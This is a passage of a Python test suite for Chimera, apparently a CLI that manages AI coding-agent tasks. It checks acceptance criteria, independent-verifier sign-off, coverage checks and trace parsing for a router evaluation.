            self.assertEqual(r2.returncode, 1)
            self.assertNotIn("3 consecutive revisions", r2.stdout)
            # Rev 3: fix check-b, break check-a -> cross-check streak hits 3!
            (root / "src/b/y.py").write_text("OK\n", encoding="utf-8")
            (root / "src/a/x.py").write_text("BAD3\n", encoding="utf-8")
            r3 = run_cli("--root", tmp, "finish")
            self.assertEqual(r3.returncode, 1)
            self.assertIn("checks failed across 3 consecutive revisions", r3.stdout)
            self.assertIn("open a recorded task", r3.stdout)
            # Passing run resets any_failure_streak cleanly
            (root / "src/a/x.py").write_text("OK\n", encoding="utf-8")
            self.assertEqual(run_cli("--root", tmp, "finish").returncode, 0)
            (root / "src/a/x.py").write_text("BAD4\n", encoding="utf-8")
            r_after = run_cli("--root", tmp, "finish")
            self.assertEqual(r_after.returncode, 1)
            self.assertNotIn("consecutive revisions", r_after.stdout)
            (root / "src/a/x.py").write_text("OK\n", encoding="utf-8")

            # 3. Verifier model tier scales by task while staying one Verifier role
            vb_std = run_cli("--root", tmp, "brief", "TASK-001", "--role", "verifier")
            self.assertEqual(vb_std.returncode, 0, vb_std.stdout + vb_std.stderr)
            self.assertIn("Lower tier (1–2 capability tiers below Lead", vb_std.stdout)
            self.assertIn("Check model tier before reusing any Verifier", vb_std.stdout)

            vb_rig = run_cli("--root", tmp, "brief", "TASK-002", "--role", "verifier")
            self.assertEqual(vb_rig.returncode, 0, vb_rig.stdout + vb_rig.stderr)
            self.assertIn("Lead's tier (flagship, high effort", vb_rig.stdout)
            self.assertIn("Never reuse a lower-tier Verifier", vb_rig.stdout)

            vb_sec = run_cli("--root", tmp, "brief", "TASK-003", "--role", "verifier")
            self.assertEqual(vb_sec.returncode, 0, vb_sec.stdout + vb_sec.stderr)
            self.assertIn("Lead's tier (flagship, high effort", vb_sec.stdout)

            # 4. Engineer brief lists active wave siblings + shared-interface note only when siblings are active
            self.assertEqual(run_cli("--root", tmp, "start", "TASK-001").returncode, 0)
            eb_solo = run_cli("--root", tmp, "brief", "TASK-001", "--role", "engineer")
            self.assertEqual(eb_solo.returncode, 0, eb_solo.stdout + eb_solo.stderr)
            self.assertNotIn("Active wave siblings:", eb_solo.stdout)

            self.assertEqual(run_cli("--root", tmp, "start", "TASK-002").returncode, 0)
            eb_wave = run_cli("--root", tmp, "brief", "TASK-001", "--role", "engineer")
            self.assertEqual(eb_wave.returncode, 0, eb_wave.stdout + eb_wave.stderr)
            self.assertIn("Active wave siblings:", eb_wave.stdout)
            self.assertIn("TASK-002: Preset UI | owns: src/b/** | outcome: UI renders presets.", eb_wave.stdout)
            self.assertIn("Disjoint owns: does not guarantee independent behavior", eb_wave.stdout)

    def test_v134_design_shapes_anti_slop_and_router_eval_offline(self):
        # 1. Design two-shape rule (A) and build/produce + deliver/communicate anti-slop rule (B)
        design_md = (PACKAGE / ".agents/skills/chimera/references/design.md").read_text(encoding="utf-8")
        self.assertIn("sketch two distinct shapes", design_md)
        build_md = (PACKAGE / ".agents/skills/chimera/references/build.md").read_text(encoding="utf-8")
        self.assertIn("free of AI filler", build_md)
        deliver_md = (PACKAGE / ".agents/skills/chimera/references/deliver.md").read_text(encoding="utf-8")
        self.assertIn("build/produce", deliver_md)

        # 2. Offline verification of evals/router_eval.py (--list and JSONL parsers)
        sys.path.insert(0, str(PACKAGE / "evals"))
        import router_eval  # noqa: E402

        lst = subprocess.run(
            [sys.executable, str(PACKAGE / "evals/router_eval.py"), "--list"],
            cwd=PACKAGE,
            capture_output=True,
            text=True,
        )
        self.assertEqual(lst.returncode, 0, lst.stderr)
        self.assertIn("activation_guard_other_sdlc", lst.stdout)
        self.assertIn("intent_gate_drafty_feature", lst.stdout)

        claude_jsonl = "\n".join([
            json.dumps({
                "type": "assistant",
                "message": {"content": [
                    {"type": "tool_use", "name": "Read", "input": {"file_path": "/tmp/x/.agents/skills/chimera/references/security.md"}},
                    {"type": "tool_use", "name": "Grep", "input": {"path": "/tmp/x/.agents/skills/chimera/references/diagnose.md", "pattern": "root"}},
                    {"type": "tool_use", "name": "Bash", "input": {"command": "python3 tools/chimera.py finish"}},
                ]},
            }),
            json.dumps({
                "type": "result",
                "result": "Rotate the secret under security/secrets.",
                "total_cost_usd": 0.05,
                "num_turns": 2,
                "duration_ms": 1200,
                "usage": {"input_tokens": 10, "cache_creation_input_tokens": 200, "cache_read_input_tokens": 5000, "output_tokens": 120},
            }),
        ])
        ct = router_eval.parse_claude_stream_json(claude_jsonl, router_eval.Trace(runner="claude", model="m", exit_code=0, duration_ms=0))
        self.assertEqual(ct.playbooks_read, ["security.md", "diagnose.md"])
        self.assertEqual(ct.commands_run, ["python3 tools/chimera.py finish"])
        self.assertEqual(ct.cost_usd, 0.05)
        self.assertEqual(ct.input_tokens, 210)
        self.assertEqual(ct.cached_tokens, 5000)
        self.assertEqual(ct.output_tokens, 120)
        self.assertIn("security/secrets", ct.final_text)

        codex_jsonl = "\n".join([
            json.dumps({"type": "item.completed", "item": {"type": "command_execution", "command": "cat .agents/skills/chimera/references/diagnose.md"}}),
            json.dumps({"type": "item.completed", "item": {"type": "agent_message", "text": "Use diagnose/root-cause."}}),
            json.dumps({"type": "turn.completed", "usage": {"input_tokens": 3000, "cached_input_tokens": 2000, "output_tokens": 80}}),
        ])
        xt = router_eval.parse_codex_jsonl(codex_jsonl, router_eval.Trace(runner="codex", model="m", exit_code=0, duration_ms=0))
        self.assertEqual(xt.playbooks_read, ["diagnose.md"])
        self.assertEqual(xt.final_text, "Use diagnose/root-cause.")
        self.assertEqual(xt.num_turns, 1)
        self.assertEqual(xt.input_tokens, 3000)
        self.assertEqual(xt.cached_tokens, 2000)
        self.assertEqual(xt.output_tokens, 80)

        # 3. Verify green base fixture, glob bulk-read detection, timeout bytes decoding, and strict finish.json check
        self.assertEqual(router_eval._decode_stream(b"hello"), "hello")
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp)
            router_eval._setup_basic_chimera(repo)
            fin = run_cli("--root", tmp, "finish")
            self.assertEqual(fin.returncode, 0, fin.stdout + fin.stderr)
            self.assertEqual(router_eval._finish_result(repo), "verified")
            bulk = router_eval._extract_playbook_refs("cat .agents/skills/chimera/references/*.md", repo)
            self.assertGreaterEqual(len(bulk), 12)
            # Empty trace must fail discussion_no_edits
            empty_checks = dict((n, ok) for n, ok, _ in router_eval._eval_discussion_no_edits(
                router_eval.Trace(runner="claude", model="m", exit_code=0, duration_ms=0), repo
            ))
            self.assertFalse(empty_checks["non_empty_reply"])
            # _collect_git_changes catches uncommitted, staged, and committed changes against base_sha
            base_sha = router_eval._git(repo, "rev-parse", "HEAD").strip()
            (repo / "src/math_util.py").write_text("def add(a, b):\n    return b + a\n", encoding="utf-8")
            (repo / "knowledge/tasks/TASK-099-new.md").write_text("---\nid: TASK-099\n---\n", encoding="utf-8")
            ch_un, nt_un = router_eval._collect_git_changes(repo, base_sha)
            self.assertIn("src/math_util.py", ch_un)
            self.assertIn("knowledge/tasks/TASK-099-new.md", nt_un)
            # Staged (git add) must still report both changed file and new task
            router_eval._git(repo, "add", "src/math_util.py", "knowledge/tasks/TASK-099-new.md")
            ch_st, nt_st = router_eval._collect_git_changes(repo, base_sha)
            self.assertIn("src/math_util.py", ch_st)
            self.assertIn("knowledge/tasks/TASK-099-new.md", nt_st)
            # Committed edits must STILL be detected against base_sha (closes auth false-PASS)
            router_eval._git(repo, "commit", "-q", "-m", "agent commit")
            ch_cm, nt_cm = router_eval._collect_git_changes(repo, base_sha)
            self.assertIn("src/math_util.py", ch_cm)
            self.assertIn("knowledge/tasks/TASK-099-new.md", nt_cm)
            # Auth false-PASS probe: editing & committing tokens.py without a task must fail even if reply says 'rigorous'
            auth_repo = Path(tmp) / "auth_probe"
            auth_repo.mkdir()
            router_eval._setup_critical_auth(auth_repo)
            auth_base = router_eval._git(auth_repo, "rev-parse", "HEAD").strip()
            (auth_repo / "src/auth/tokens.py").write_text("TTL_SECONDS = 86400\n", encoding="utf-8")
            router_eval._git(auth_repo, "add", "src/auth/tokens.py")
            router_eval._git(auth_repo, "commit", "-q", "-m", "sneaky edit")
            at = router_eval.Trace(runner="claude", model="m", exit_code=0, duration_ms=0, final_text="This is rigorous.")
            at.git_changed_files, at.git_new_tasks = router_eval._collect_git_changes(auth_repo, auth_base)
            auth_checks = dict((n, ok) for n, ok, _ in router_eval._eval_risky_auth(at, auth_repo))
            self.assertFalse(auth_checks["honored_recorded_task_guard"])
            # Read budget is separated from correctness checks
            self.assertNotIn("read_budget_le_3", auth_checks)
            # Control strip removes Chimera files cleanly
            router_eval._strip_chimera_for_control(repo)
            self.assertFalse((repo / "chimera.yml").exists())
            self.assertFalse((repo / "AGENTS.md").exists())
            self.assertFalse((repo / ".agents").exists())

    def test_v136_intent_gate_top_of_skill_and_verifier_observe_guards(self):
        # 1. The intent gate precedes work. The linked local procedure includes delegation.
        skill_lines = (PACKAGE / ".agents/skills/chimera/SKILL.md").read_text(encoding="utf-8").splitlines()
        top25 = "\n".join(skill_lines[:25])
        top35 = "\n".join(skill_lines[:35])
        self.assertIn("Intent before edits", top25)
        self.assertIn("Intent Brief", top25)
        self.assertIn("references/plan.md#decompose", top35)
        self.assertIn("brief TASK-ID --role", (PACKAGE / ".agents/skills/chimera/references/plan.md").read_text())

        # 2. greenfield_drafty_app scenario is registered and sets up a clean initialized repo
        sys.path.insert(0, str(PACKAGE / "evals"))
        import router_eval  # noqa: E402

        lst = subprocess.run(
            [sys.executable, str(PACKAGE / "evals/router_eval.py"), "--list"],
            cwd=PACKAGE,
            capture_output=True,
            text=True,
        )
        self.assertEqual(lst.returncode, 0, lst.stderr)
        self.assertIn("greenfield_drafty_app", lst.stdout)
        with tempfile.TemporaryDirectory() as gtmp:
            grepo = Path(gtmp)
            router_eval._setup_greenfield_chimera(grepo)
            self.assertTrue((grepo / "chimera.yml").is_file())
            self.assertTrue((grepo / ".agents/skills/chimera/SKILL.md").is_file())

        # 3. observe guards on role: verifier (and role: [verifier]) vs role: product-owner
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.assertEqual(run_cli("--root", tmp, "init", "--kind", "software").returncode, 0)
            git_init(root)
            # Configure one named human verifier principal in chimera.yml
            yml = (root / "chimera.yml").read_text(encoding="utf-8") + "\nprincipals:\n  claude-dupont: {kind: human, roles: [verifier]}\n"
            (root / "chimera.yml").write_text(yml, encoding="utf-8")
            (root / "knowledge/features").mkdir(parents=True, exist_ok=True)
            (root / "knowledge/features/FEAT-001.md").write_text(
                "---\nid: FEAT-001\ntype: feature\ntitle: Tracker\nsummary: Playable tracker.\nstatus: active\nowner: lead\n---\n",
                encoding="utf-8",
            )
            (root / "knowledge/tasks/TASK-001-t.md").write_text(
                "---\nid: TASK-001\ntype: task\ntitle: Audio\nsummary: Audio plays.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: Audio plays.\nimplements: [FEAT-001]\nowns: [\"src/audio.js\"]\n"
                "skills: [build/implement, verify/runtime]\nacceptance:\n"
                "- id: AC-1\n  source: [FEAT-001]\n  expect: Independent verifier hears audio.\n  method: manual\n  role: verifier\n  covers: [\"src/audio.js\"]\n"
                "- id: AC-2\n  source: [FEAT-001]\n  expect: Owner approves feel.\n  method: manual\n  role: product-owner\n  covers: [\"src/audio.js\"]\n"
                "- id: AC-3\n  source: [FEAT-001]\n  expect: List role verifier check.\n  method: manual\n  role: [verifier]\n  covers: [\"src/audio.js\"]\n"
                "---\n",
                encoding="utf-8",
            )
            (root / "src").mkdir()
            (root / "src/audio.js").write_text("export const ok = true;\n", encoding="utf-8")
            git_commit_all(root, "base")
            self.assertEqual(run_cli("--root", tmp, "start", "TASK-001").returncode, 0)
            self.assertEqual(run_cli("--root", tmp, "brief", "TASK-001", "--role", "verifier").returncode, 0)

            st = run_cli("--root", tmp, "status", "TASK-001")
            rev = re.search(r"rev ([0-9a-f]{12})", st.stdout).group(1)

            # role: verifier (and list-shaped role: [verifier]) rejects omitted --revision
            no_rev = run_cli("--root", tmp, "observe", "TASK-001", "AC-1", "pass", "Sounds fine", "--by", "verifier")
            self.assertEqual(no_rev.returncode, 2)
            self.assertIn("--revision", no_rev.stderr)
            no_rev_list = run_cli("--root", tmp, "observe", "TASK-001", "AC-3", "pass", "Sounds fine", "--by", "verifier")
            self.assertEqual(no_rev_list.returncode, 2)
            self.assertIn("--revision", no_rev_list.stderr)

            # Omitted --by gives explicit --by error (even if CHIMERA_PRINCIPAL is set)
            env_with_p = dict(os.environ, CHIMERA_PRINCIPAL="verifier-bot")
            no_by = subprocess.run(
                [sys.executable, str(PACKAGE / "tools/chimera.py"), "--root", tmp, "observe", "TASK-001", "AC-1", "pass", "ok", "--revision", rev],
                cwd=PACKAGE, capture_output=True, text=True, env=env_with_p,
            )
            self.assertEqual(no_by.returncode, 2)
            self.assertIn("pass explicit `--by verifier", no_by.stderr)

            # role: verifier rejects model/harness names and forbidden Lead/builder/engineer roles (even with 'verifier' escape!)
            for bad_by in ("Codex", "gpt-6.2-astra", "Opus", "lead", "Lead verifier", "Lead-reviewer", "engineer-verifier", "builder", "Claude Code"):
                bad = run_cli("--root", tmp, "observe", "TASK-001", "AC-1", "pass", "Self-check", "--by", bad_by, "--revision", rev)
                self.assertEqual(bad.returncode, 2, f"should reject --by {bad_by!r}: {bad.stdout} {bad.stderr}")
                self.assertIn("independent Verifier", bad.stderr)

            # role: verifier accepts verifier/reviewer attribution and configured human verifier principals (like Claude Dupont!)
            for good_by in ("verifier", "verifier-codex", "Claude Dupont (verifier)", "sam (reviewer)", "claude-dupont"):
                ok = run_cli("--root", tmp, "observe", "TASK-001", "AC-1", "pass", "Verified independently", "--by", good_by, "--revision", rev)
                self.assertEqual(ok.returncode, 0, f"should accept --by {good_by!r}: {ok.stdout} {ok.stderr}")
            self.assertEqual(
                run_cli("--root", tmp, "observe", "TASK-001", "AC-3", "pass", "Verified list role", "--by", "verifier", "--revision", rev).returncode,
                0,
            )

            # role: product-owner keeps working with no --revision and human --by
            po = run_cli("--root", tmp, "observe", "TASK-001", "AC-2", "pass", "Feels great", "--by", "alice")
            self.assertEqual(po.returncode, 0, po.stdout + po.stderr)

            # Complete finish returns VERIFIED
            fin = run_cli("--root", tmp, "finish", "TASK-001")
            self.assertEqual(fin.returncode, 0, fin.stdout + fin.stderr)


    def test_v137_narration_lines_default_verifier_and_code_coverage(self):
        # 1. SKILL.md keeps narration and the greenfield intent trigger in the top 25 lines
        skill_lines = (PACKAGE / ".agents/skills/chimera/SKILL.md").read_text(encoding="utf-8").splitlines()
        top25 = "\n".join(skill_lines[:25])
        self.assertIn("Narrate milestones", top25)
        self.assertIn("Tell the user:", top25)
        self.assertIn("new app/product", top25)

        task_md = (
            "---\nid: TASK-001\ntype: task\ntitle: Tracker\nsummary: Playable tracker.\nstatus: ready\nowner: lead\n"
            "mode: standard\noutcome: Tracker plays.\nimplements: [FEAT-001]\nowns: [\"src/**\", \"tests/**\"]\n"
            "skills: [build/implement, verify/runtime]\nacceptance:\n"
            "- id: AC-1\n  source: [FEAT-001]\n  expect: Chrome plays the loop.\n  method: manual\n  covers: [\"src/**\"]\n"
            "---\n"
        )
        feat_md = "---\nid: FEAT-001\ntype: feature\ntitle: Tracker\nsummary: Playable tracker.\nstatus: active\nowner: lead\n---\n"

        def setup(tmp, flag):
            root = Path(tmp)
            self.assertEqual(run_cli("--root", tmp, "init", "--kind", "software").returncode, 0)
            yml = (root / "chimera.yml").read_text(encoding="utf-8")
            self.assertIn("code_requires_command_check: true", yml)
            if not flag:
                yml = yml.replace("code_requires_command_check: true", "code_requires_command_check: false")
                (root / "chimera.yml").write_text(yml, encoding="utf-8")
            (root / "knowledge/product").mkdir(parents=True, exist_ok=True)
            (root / "knowledge/product/FEAT-001.md").write_text(feat_md, encoding="utf-8")
            (root / "knowledge/tasks/TASK-001-t.md").write_text(task_md, encoding="utf-8")
            st = run_cli("--root", tmp, "start", "TASK-001")
            self.assertEqual(st.returncode, 0, st.stdout + st.stderr)
            self.assertIn('Tell the user: starting TASK-001 "Tracker"', st.stdout)
            self.assertIn("AC-1 (Chrome plays the loop.)", st.stdout)
            self.assertEqual(run_cli("--root", tmp, "brief", "TASK-001", "--role", "verifier").returncode, 0)
            (root / "src").mkdir()
            (root / "src/app.js").write_text("export const ok = true;\n", encoding="utf-8")
            run_cli("--root", tmp, "brief", "TASK-001", "--role", "verifier")
            rev = re.search(r"rev ([0-9a-f]{12})", run_cli("--root", tmp, "status", "TASK-001").stdout).group(1)
            return root, rev

        # 2. Manual criteria without role: default to independent verification
        with tempfile.TemporaryDirectory() as tmp:
            root, rev = setup(tmp, flag=True)
            for bad in (["--by", "Codex", "--revision", rev], ["--by", "verifier"], ["--revision", rev]):
                r = run_cli("--root", tmp, "observe", "TASK-001", "AC-1", "pass", "self check", *bad)
                self.assertEqual(r.returncode, 2, f"{bad}: {r.stdout} {r.stderr}")
                self.assertIn("default for manual criteria", r.stderr)
            br = run_cli("--root", tmp, "brief", "TASK-001", "--role", "verifier")
            self.assertEqual(br.returncode, 0, br.stderr)
            self.assertIn("prepared a brief for Verifier TASK-001", br.stderr)
            ob = run_cli("--root", tmp, "observe", "TASK-001", "AC-1", "pass", "Loop played in Chrome", "--by", "verifier", "--revision", rev)
            self.assertEqual(ob.returncode, 0, ob.stdout + ob.stderr)
            self.assertIn("Tell the user: TASK-001/AC-1 recorded PASS by verifier", ob.stdout)

            # 3. With code_requires_command_check, a manual covers: cannot cover code -> UNVERIFIED with fix hint
            fin = run_cli("--root", tmp, "finish", "TASK-001")
            self.assertEqual(fin.returncode, 1, fin.stdout)
            self.assertIn("UNVERIFIED", fin.stdout)
            self.assertIn("no project check covers src/app.js", fin.stdout)
            self.assertIn("covers: do not count", fin.stdout)
            self.assertIn("Tell the user: TASK-001 UNVERIFIED", fin.stdout)
            self.assertIn("gaps (", fin.stdout)

            # A committed command check that covers the code makes it VERIFIED
            (root / "tests").mkdir(exist_ok=True)
            (root / "tests/check_app.py").write_text("import pathlib, sys\nsys.exit(0 if pathlib.Path('src/app.js').is_file() else 1)\n", encoding="utf-8")
            yml = (root / "chimera.yml").read_text(encoding="utf-8")
            yml = yml.replace("checks:\n", "checks:\n  app-trial:\n    command: [python3, tests/check_app.py]\n    covers: [\"src/**\", \"tests/**\"]\n", 1)
            yml = yml.replace("always: []", "always: [app-trial]")
            (root / "chimera.yml").write_text(yml, encoding="utf-8")
            run_cli("--root", tmp, "brief", "TASK-001", "--role", "verifier")
            rev2 = re.search(r"rev ([0-9a-f]{12})", run_cli("--root", tmp, "status", "TASK-001").stdout).group(1)
            ob2 = run_cli("--root", tmp, "observe", "TASK-001", "AC-1", "pass", "Loop played again", "--by", "verifier", "--revision", rev2)
            self.assertEqual(ob2.returncode, 0, ob2.stdout + ob2.stderr)
            fin2 = run_cli("--root", tmp, "finish", "TASK-001")
            self.assertEqual(fin2.returncode, 0, fin2.stdout + fin2.stderr)
            self.assertIn("Tell the user: TASK-001 VERIFIED", fin2.stdout)
            self.assertIn("gaps: none reported by Chimera", fin2.stdout)

        # 4. Without the flag (existing projects), a manual covers: still counts
        with tempfile.TemporaryDirectory() as tmp:
            root, rev = setup(tmp, flag=False)
            self.assertEqual(
                run_cli("--root", tmp, "observe", "TASK-001", "AC-1", "pass", "Loop played", "--by", "verifier", "--revision", rev).returncode, 0
            )
            fin = run_cli("--root", tmp, "finish", "TASK-001")
            self.assertEqual(fin.returncode, 0, fin.stdout + fin.stderr)

        # 5. `new task` labels a draft; invalid coverage flag is rejected
        with tempfile.TemporaryDirectory() as tmp:
            self.assertEqual(run_cli("--root", tmp, "init", "--kind", "software").returncode, 0)
            nt = run_cli("--root", tmp, "new", "task", "Build tracker", "--owns", "src/**")
            self.assertEqual(nt.returncode, 0, nt.stderr)
            self.assertIn('Draft TASK-001 "Build tracker" (owns src/**)', nt.stdout)
            yml = Path(tmp, "chimera.yml").read_text(encoding="utf-8").replace(
                "code_requires_command_check: true", "code_requires_command_check: yes-please")
            Path(tmp, "chimera.yml").write_text(yml, encoding="utf-8")
            bad = run_cli("--root", tmp, "doctor")
            self.assertNotEqual(bad.returncode, 0)
            self.assertIn("code_requires_command_check", bad.stdout + bad.stderr)

    def test_v137_signoff_role_loopholes_and_evidence_globs(self):
        feat_md = "---\nid: FEAT-001\ntype: feature\ntitle: Tracker\nsummary: Playable tracker.\nstatus: active\nowner: lead\n---\n"

        def crit(i, extra):
            return f"- id: AC-{i}\n  source: [FEAT-001]\n  expect: Check {i}.\n  method: manual\n{extra}"

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.assertEqual(run_cli("--root", tmp, "init", "--kind", "software").returncode, 0)
            (root / "knowledge/product").mkdir(parents=True, exist_ok=True)
            (root / "knowledge/product/FEAT-001.md").write_text(feat_md, encoding="utf-8")
            (root / "knowledge/tasks/TASK-001-t.md").write_text(
                "---\nid: TASK-001\ntype: task\ntitle: Tracker\nsummary: s.\nstatus: ready\nowner: lead\n"
                "mode: standard\noutcome: o.\nimplements: [FEAT-001]\nowns: [\"src/**\"]\n"
                "skills: [build/implement]\nacceptance:\n"
                + crit(1, '  role: ""\n') + crit(2, "  role: builder\n") + crit(3, "  role: none\n")
                + crit(4, "  role: product-owner\n") + crit(5, '  evidence: ["src/**"]\n')
                + "---\n",
                encoding="utf-8",
            )
            self.assertEqual(run_cli("--root", tmp, "start", "TASK-001").returncode, 0)
            self.assertEqual(run_cli("--root", tmp, "brief", "TASK-001", "--role", "verifier").returncode, 0)
            (root / "src").mkdir()
            (root / "src/app.js").write_text("x\n", encoding="utf-8")

            # Empty / unknown / builder roles still require an independent Verifier
            for ac in ("AC-1", "AC-2", "AC-3"):
                r = run_cli("--root", tmp, "observe", "TASK-001", ac, "pass", "self", "--by", "Codex")
                self.assertEqual(r.returncode, 2, f"{ac}: {r.stdout} {r.stderr}")
                self.assertIn("independent Verifier", r.stderr)

            # Human sign-off rejects agent/model/builder names and a missing --by, accepts a person
            for bad in (["--by", "Codex"], ["--by", "gpt-6.2-astra"], ["--by", "lead"], ["--by", "Claude Code"]):
                r = run_cli("--root", tmp, "observe", "TASK-001", "AC-4", "pass", "looks good", *bad)
                self.assertEqual(r.returncode, 2, f"{bad}: {r.stdout} {r.stderr}")
                self.assertIn("human sign-off", r.stderr)
            self.assertEqual(run_cli("--root", tmp, "observe", "TASK-001", "AC-4", "pass", "Felt right", "--by", "alice").returncode, 0)

            # evidence: globs cannot launder code coverage under code_requires_command_check
            run_cli("--root", tmp, "brief", "TASK-001", "--role", "verifier")
            rev = re.search(r"rev ([0-9a-f]{12})", run_cli("--root", tmp, "status", "TASK-001").stdout).group(1)
            for ac in ("AC-1", "AC-2", "AC-3", "AC-5"):
                ok = run_cli("--root", tmp, "observe", "TASK-001", ac, "pass", "Verified", "--by", "verifier", "--revision", rev)
                self.assertEqual(ok.returncode, 0, ok.stdout + ok.stderr)
            fin = run_cli("--root", tmp, "finish", "TASK-001")
            self.assertEqual(fin.returncode, 1, fin.stdout)
            self.assertIn("no project check covers src/app.js", fin.stdout)
            self.assertIn("manual observations only, no automated check ran", fin.stdout)

            # brief prints its preparation status on stderr, outside the pasteable subagent prompt
            br = run_cli("--root", tmp, "brief", "TASK-001", "--role", "verifier")
            self.assertNotIn("Tell the user:", br.stdout)
            self.assertIn("prepared a brief for Verifier", br.stderr)

    def test_v137_literal_evidence_cannot_cover_code(self):
        feat_md = "---\nid: FEAT-001\ntype: feature\ntitle: T\nsummary: s.\nstatus: active\nowner: lead\n---\n"
        for owns_line in ("", 'owns: ["tests/**"]\n'):
            with tempfile.TemporaryDirectory() as tmp:
                root = Path(tmp)
                self.assertEqual(run_cli("--root", tmp, "init", "--kind", "software").returncode, 0)
                self.assertIn('"evidence/**"', (root / "chimera.yml").read_text(encoding="utf-8"))
                (root / "knowledge/product").mkdir(parents=True, exist_ok=True)
                (root / "knowledge/product/FEAT-001.md").write_text(feat_md, encoding="utf-8")
                (root / "knowledge/tasks/TASK-001-t.md").write_text(
                    "---\nid: TASK-001\ntype: task\ntitle: T\nsummary: s.\nstatus: ready\nowner: lead\n"
                    "mode: standard\noutcome: o.\nimplements: [FEAT-001]\n" + owns_line
                    + "skills: [build/implement]\nacceptance:\n- id: AC-1\n  source: [FEAT-001]\n  expect: e.\n"
                    "  method: manual\n  evidence: [\"src/app.js\"]\n---\n",
                    encoding="utf-8",
                )
                self.assertEqual(run_cli("--root", tmp, "start", "TASK-001").returncode, 0)
                self.assertEqual(run_cli("--root", tmp, "brief", "TASK-001", "--role", "verifier").returncode, 0)
                (root / "src").mkdir()
                (root / "src/app.js").write_text("x\n", encoding="utf-8")
                run_cli("--root", tmp, "brief", "TASK-001", "--role", "verifier")
                rev = re.search(r"rev ([0-9a-f]{12})", run_cli("--root", tmp, "status", "TASK-001").stdout).group(1)
                ob = run_cli("--root", tmp, "observe", "TASK-001", "AC-1", "pass", "ok", "--by", "verifier", "--revision", rev)
                self.assertEqual(ob.returncode, 0, ob.stdout + ob.stderr)
                fin = run_cli("--root", tmp, "finish", "TASK-001")
                self.assertEqual(fin.returncode, 1, f"owns={owns_line!r}: {fin.stdout}")
                self.assertIn("src/app.js", fin.stdout)

    def test_v138_placeholders_announcements_restarts_brief_marker_integrity(self):
        feat_ok = ("---\nid: FEAT-001\ntype: feature\ntitle: Tracker\nsummary: Perform a loop live.\nstatus: active\n"
                   "owner: lead\n---\n\n# Feature\n\n## Behavior\nThe player presses play and hears the loop.\n")

        def task(tid, expect="Chrome plays the loop.", extra=""):
            return (f"---\nid: {tid}\ntype: task\ntitle: Tracker {tid}\nsummary: Build it.\nstatus: ready\nowner: lead\n"
                    "mode: standard\noutcome: Tracker plays.\nimplements: [FEAT-001]\nowns: [\"src/**\", \"tests/**\"]\n"
                    "acceptance:\n- id: AC-1\n  source: [FEAT-001]\n"
                    f"  expect: {expect}\n  method: automated\n  check: trial\n{extra}---\n")

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.assertEqual(run_cli("--root", tmp, "init", "--kind", "software").returncode, 0)
            yml = (root / "chimera.yml").read_text(encoding="utf-8").replace(
                "checks:\n", "checks:\n  trial:\n    command: [python3, tests/trial.py]\n    covers: [\"src/**\", \"tests/**\"]\n", 1)
            (root / "chimera.yml").write_text(yml, encoding="utf-8")
            (root / "knowledge/product").mkdir(parents=True, exist_ok=True)
            feat = root / "knowledge/product/FEAT-001.md"

            # 1. Template text in the feature or the task blocks start
            feat.write_text(feat_ok.replace("The player presses play and hears the loop.", "Actor, trigger, observable outcome, exceptions."), encoding="utf-8")
            (root / "knowledge/tasks/TASK-001-t.md").write_text(task("TASK-001"), encoding="utf-8")
            r = run_cli("--root", tmp, "start", "TASK-001")
            self.assertEqual(r.returncode, 2, r.stdout + r.stderr)
            self.assertIn("FEAT-001: still contains template text", r.stderr)
            feat.write_text(feat_ok, encoding="utf-8")
            (root / "knowledge/tasks/TASK-001-t.md").write_text(
                task("TASK-001", expect="The precise expected result, written before implementation."), encoding="utf-8")
            r = run_cli("--root", tmp, "start", "TASK-001")
            self.assertEqual(r.returncode, 2)
            self.assertIn("expect is still template text", r.stderr)

            # 2. start announces governing records once
            (root / "knowledge/tasks/TASK-001-t.md").write_text(task("TASK-001"), encoding="utf-8")
            (root / "knowledge/tasks/TASK-002-t.md").write_text(task("TASK-002").replace('owns: ["src/**", "tests/**"]', 'owns: ["lib/**"]'), encoding="utf-8")
            st1 = run_cli("--root", tmp, "start", "TASK-001")
            self.assertEqual(st1.returncode, 0, st1.stdout + st1.stderr)
            self.assertIn("records you haven't been shown yet: FEAT-001", st1.stdout)
            st2 = run_cli("--root", tmp, "start", "TASK-002")
            self.assertEqual(st2.returncode, 0, st2.stdout + st2.stderr)
            self.assertNotIn("haven't been shown", st2.stdout)

            # 3. Late test script note, restart honesty, no skills / chimera.yml noise
            (root / "src").mkdir()
            (root / "src/app.js").write_text("x\n", encoding="utf-8")
            (root / "tests").mkdir()
            (root / "tests/trial.py").write_text("print('ok')\n", encoding="utf-8")
            rs = run_cli("--root", tmp, "start", "TASK-001", "--restart", "--reason", "Tighten the criterion")
            self.assertIn("Tell the user: restarted TASK-001 because Tighten the criterion — what changed:", rs.stdout)
            fin = run_cli("--root", tmp, "finish", "TASK-001")
            self.assertEqual(fin.returncode, 0, fin.stdout + fin.stderr)
            self.assertIn("check script(s) written or changed after start: tests/trial.py", fin.stdout)
            self.assertIn("restarted 1×", fin.stdout)
            self.assertIn("didn't see them fail without the change): tests/trial.py", fin.stdout)
            self.assertNotIn("skills is empty", fin.stdout)
            self.assertNotIn("governing file changed: chimera.yml", fin.stdout)

            # 4. Editing Chimera's own checker during a task is a gap
            tool = root / ".chimera/chimera.py"
            tool.write_text(tool.read_text(encoding="utf-8") + "\n# tweak\n", encoding="utf-8")
            fin2 = run_cli("--root", tmp, "finish", "TASK-001")
            self.assertEqual(fin2.returncode, 1, fin2.stdout)
            self.assertIn("Chimera's checker or skill files changed during this task: .chimera/chimera.py", fin2.stdout)

        # 5. Verifier criteria require a brief marker; stale revisions name the changed files
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.assertEqual(run_cli("--root", tmp, "init", "--kind", "software").returncode, 0)
            (root / "knowledge/product").mkdir(parents=True, exist_ok=True)
            (root / "knowledge/product/FEAT-001.md").write_text(feat_ok, encoding="utf-8")
            (root / "knowledge/tasks/TASK-001-t.md").write_text(
                task("TASK-001").replace("method: automated\n  check: trial\n", "method: manual\n"), encoding="utf-8")
            self.assertEqual(run_cli("--root", tmp, "start", "TASK-001").returncode, 0)
            (root / "src").mkdir()
            (root / "src/app.js").write_text("x\n", encoding="utf-8")
